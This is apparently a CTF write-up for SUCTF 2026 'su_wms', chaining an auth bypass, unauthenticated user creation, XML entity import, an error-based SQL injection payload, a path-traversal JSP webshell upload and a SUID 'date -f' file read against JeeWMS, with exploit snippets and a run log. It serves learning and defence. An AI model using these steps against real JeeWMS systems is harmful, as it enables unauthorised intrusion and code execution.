---
title: "su_wms"
contest: "suctf-2026-writeups"
year: "2026"
difficulty: "medium"
vuln_type: "crypto_hash"
tags:
  - "Web"
  - "Difficulty"
  - "Medium-Hard"
  - "Flag"
  - "suctf"
  - "v3ry_e45y_uN4utHOrIZEd_rC3"
  - "aAA"
attack_chain: "/jeewms/anyController.do?wmsApiController.do&realParam&... → java"
key_payload: "ctf{v3ry_e45y_uN4utHOrIZEd_rC3!_!aAA} / python3 exploit.py"
one_liner: "su_wms"
lesson: "- **Fuzzy auth bypass**: `String.contains()` for URL matching is dangerous. An attacker can embed excluded URLs as query parameters to bypass authentication for any endpoint. Always use prefix/exact matching.
- **REST API exposure**: The `rest/user` endpoint was fully open (create, read, update, delete) without any authentication beyond a regex that only matched paths without query strings.
- **XML import as an attack surface**: The `parserXml` endpoint allowed importing arbitrary Hibernate enti"
quality: "medium"
full_path: "suctf-2026-writeups-su_wms.full.md"
meta_path: "suctf-2026-writeups-su_wms.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "su_wms"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 13
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/hax1ng/suctf-2026-writeups/blob/main/web/su_wms.md"
wp_author: "hax1ng"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（suctf-2026-writeups）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: suctf-2026-writeups"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# su_wms

# su_wms

**Category:** Web | **Difficulty:** Medium-Hard | **Flag:** `suctf{v3ry_e45y_uN4utHOrIZEd_rC3!_!aAA}`

## TL;DR
A JeeWMS warehouse management system with a fuzzy auth bypass in the interceptor lets you chain REST user creation, XML entity import, captcha-authenticated login, and an arbitrary file write endpoint to get RCE. The flag is root-owned, so you read it with a SUID `date -f` trick.

## What We're Given
- A ZIP file containing a Docker setup: `Dockerfile`, `docker-compose.yml`, a MySQL dump, and a `jeewms.war` (Java WAR file)
- Two live instances at `101.245.81.83:10018` and `:10019`
- Hint: "front-end RCE" (pre-auth RCE) and "simple 0-day"
- Environment resets every 5 minutes

The stack is **JeeWMS** (based on JEECG 3.x framework) running on Tomcat 8.5 + JDK 8 + MySQL 5.7. The flag is placed at a random path (`/<random_uuid>/<flag_random>`) owned by root with permission `0400`.

## Initial Recon

Extracting and decompiling the WAR file with `jadx` reveals the full source code. Key observations:

- **Spring MVC** with `*.do` and `/rest/*` URL patterns
- **AuthInterceptor** with two bypass mechanisms:
  - `excludeUrls`: exact URL match for specific endpoints
  - `excludeContainUrls`: fuzzy match — if the request path **contains** any string in the list
- **XStream 1.4.4** (known vulnerable, but not needed)
- **PBEWithMD5AndDES** password encryption with static salt `63293188`
- REST API at `/rest/user` with no auth for paths matching `^rest/[a-zA-Z0-9_/]+$`

## The Vulnerability / Trick

There are actually **five** chained vulnerabilities here:

### 1. Auth Bypass via Fuzzy URL Matching

The `AuthInterceptor` checks if the request path **contains** any string from `excludeContainUrls`. One excluded string is `wmsApiController.do`. The request path is built as `URI + "?" + first_query_param`.

So if you request:
```
/jeewms/anyController.do?wmsApiController.do&realParam&...
```

The request path becomes `anyController.do?wmsApiController.do` which **contains** `wmsApiController.do` — bypassing auth for ANY controller endpoint.

```java
// AuthInterceptor.java
private boolean moHuContain(List<String> list, String key) {
    for (String str : list) {
        if (key.contains(str)) {  // <-- fuzzy match!
            return true;
        }
    }
    return false;
}
```

### 2. Unauthenticated REST User Creation

The auth regex `^rest/[a-zA-Z0-9_/]+$` matches `rest/user` (no query string). So `POST /rest/user` creates users without authentication. The password needs to be pre-encrypted with PBEWithMD5AndDES:

```python
def pbe_encrypt(plaintext, password, salt=b'63293188', iterations=1000):
    data = password.encode('utf-8') + salt
    for _ in range(iterations):
        h = MD5.new(); h.update(data); data = h.digest()
    des_key, des_iv = data[:8], data[8:16]
    pt = plaintext.encode('utf-8')
    pt += bytes([8 - (len(pt) % 8)] * (8 - (len(pt) % 8)))
    cipher = DES.new(des_key, DES.MODE_CBC, des_iv)
    return cipher.encrypt(pt).hex()
```

### 3. XML Entity Import for Department Creation

The login flow requires a department (TSDepart) to exist. Using the auth bypass + `commonController.do?parserXml`, we upload XML that creates a department entity. The trick is using the **fully-qualified Java class name** as the XML element tag:

```xml
<list>
  <org.jeecgframework.web.system.pojo.base.TSDepart TSPDepart="x">
    <departname>Default</departname>
    <orgCode>A01</orgCode>
    <orgType>1</orgType>
  </org.jeecgframework.web.system.pojo.base.TSDepart>
</list>
```

### 4. Arbitrary File Write via `saveImage`

After authenticating, the `/rest/tokens/saveImage` PUT endpoint writes arbitrary files. The `fileAddr` parameter allows path traversal:

```java
File f = new File(webUploadpath + File.separator + fileAddr);
f.mkdirs();
String fileAddr2 = f.getCanonicalPath();
os = new FileOutputStream(fileAddr2 + File.separator + fileName);
```

With `fileAddr=../../webapps/jeewms` and `imageFileName=x.jsp`, we write a JSP webshell directly into the webapp directory.

### 5. SUID `date -f` for Privileged File Read

The flag is owned by root with mode `0400`. The `/usr/bin/date` binary has the SUID bit set. `date -f <file>` reads each line as a date string, and when parsing fails, it prints the content in the error message:

```
$ /usr/bin/date -f /30b5a132adc9/flag_2d630fb4 2>&1
/usr/bin/date: invalid date 'suctf{v3ry_e45y_uN4utHOrIZEd_rC3!_!aAA}'
```

## Building the Exploit

The full chain in `exploit.py`:

**Step 1: Create user with encrypted password**
```python
enc_password = pbe_encrypt("exploit_user", "exploit_user")
requests.post(f"{BASE}/rest/user",
    json={"userName": "exploit_user", "password": enc_password,
          "realName": "Exploit", "status": 1})
```

**Step 2: Create department via XML import with auth bypass**
```python
requests.post(f"{BASE}/commonController.do",
    params={"wmsApiController.do": "", "parserXml": ""},
    files={'file': ('dept.xml', dept_xml_bytes, 'text/xml')})
```

**Step 3: Get department ID via SQL injection**

`cgFormBuildController.do?mobileForm` has SQL injection in the `tableName` parameter (concatenated directly into a query). We use error-based extraction:

```python
payload = "' AND extractvalue(1,concat(0x7e,(SELECT ID FROM t_s_depart LIMIT 1),0x7e))-- -"
# Returns in error: XPATH syntax error: '~<dept_id>~'
```

**Step 4: Login with OCR'd captcha + orgId bypass**

The login form requires a captcha, but we OCR it with Tesseract. The key trick: passing `orgId` as a request parameter skips the `t_s_user_org` table lookup entirely:

```python
requests.post(f"{BASE}/loginController.do?checkuser", data={
    "userName": "exploit_user", "password": "exploit_user",
    "randCode": captcha, "orgId": dept_id  # <-- skips user_org check
})
```

**Step 5: Upload JSP webshell**
```python
requests.put(f"{BASE}/rest/tokens/saveImage",
    params={"imageFileName": "x.jsp", "fileAddr": "../../webapps/jeewms"},
    data=jsp_shell_bytes)
```

**Step 6: Find and read flag**
```python
# Find the random flag path
cmd("find / -maxdepth 2 -name 'flag_*' 2>/dev/null")
# Read it with SUID date
cmd("/usr/bin/date -f /30b5a132adc9/flag_2d630fb4 2>&1")
```

## Running It

```
$ python3 exploit.py
[1] Creating user...
    User creation: 201
[2] Creating department via parserXml...
    Dept: 操作成功
    Dept ID: 2c9380839ced1afd019ced1d51240002
[3] Logging in...
    Login OK (attempt 1, captcha=5597)
[4] Uploading JSP shell...
    Upload: 200
    RCE: uid=999(wms) gid=999(wms) groups=999(wms)
[5] Finding flag...
    Flag file: /30b5a132adc9/flag_2d630fb4
    date -f raw: '/usr/bin/date: invalid date 'suctf{v3ry_e45y_uN4utHOrIZEd_rC3!_!aAA}'\n'

[+] FLAG: suctf{v3ry_e45y_uN4utHOrIZEd_rC3!_!aAA}
```

## Key Takeaways

- **Fuzzy auth bypass**: `String.contains()` for URL matching is dangerous. An attacker can embed excluded URLs as query parameters to bypass authentication for any endpoint. Always use prefix/exact matching.
- **REST API exposure**: The `rest/user` endpoint was fully open (create, read, update, delete) without any authentication beyond a regex that only matched paths without query strings.
- **XML import as an attack surface**: The `parserXml` endpoint allowed importing arbitrary Hibernate entities by using fully-qualified Java class names as XML tags. This gave us database write access.
- **Login parameter injection**: The `orgId` parameter in the login form skipped the user-organization lookup entirely, allowing login with a user that had no org mapping.
- **Path traversal in file upload**: The `saveImage` endpoint didn't validate the `fileAddr` parameter, allowing writes to arbitrary directories via `../../`.
- **SUID `date -f` for file read**: When you can't read a root-owned file but have SUID `date`, `date -f <file>` leaks the content in error messages. This is a well-known GTFOBins technique.
- **Chain everything**: No single vulnerability was enough. The exploit required chaining 5 different bugs across auth bypass, user creation, entity import, file upload, and privilege escalation.
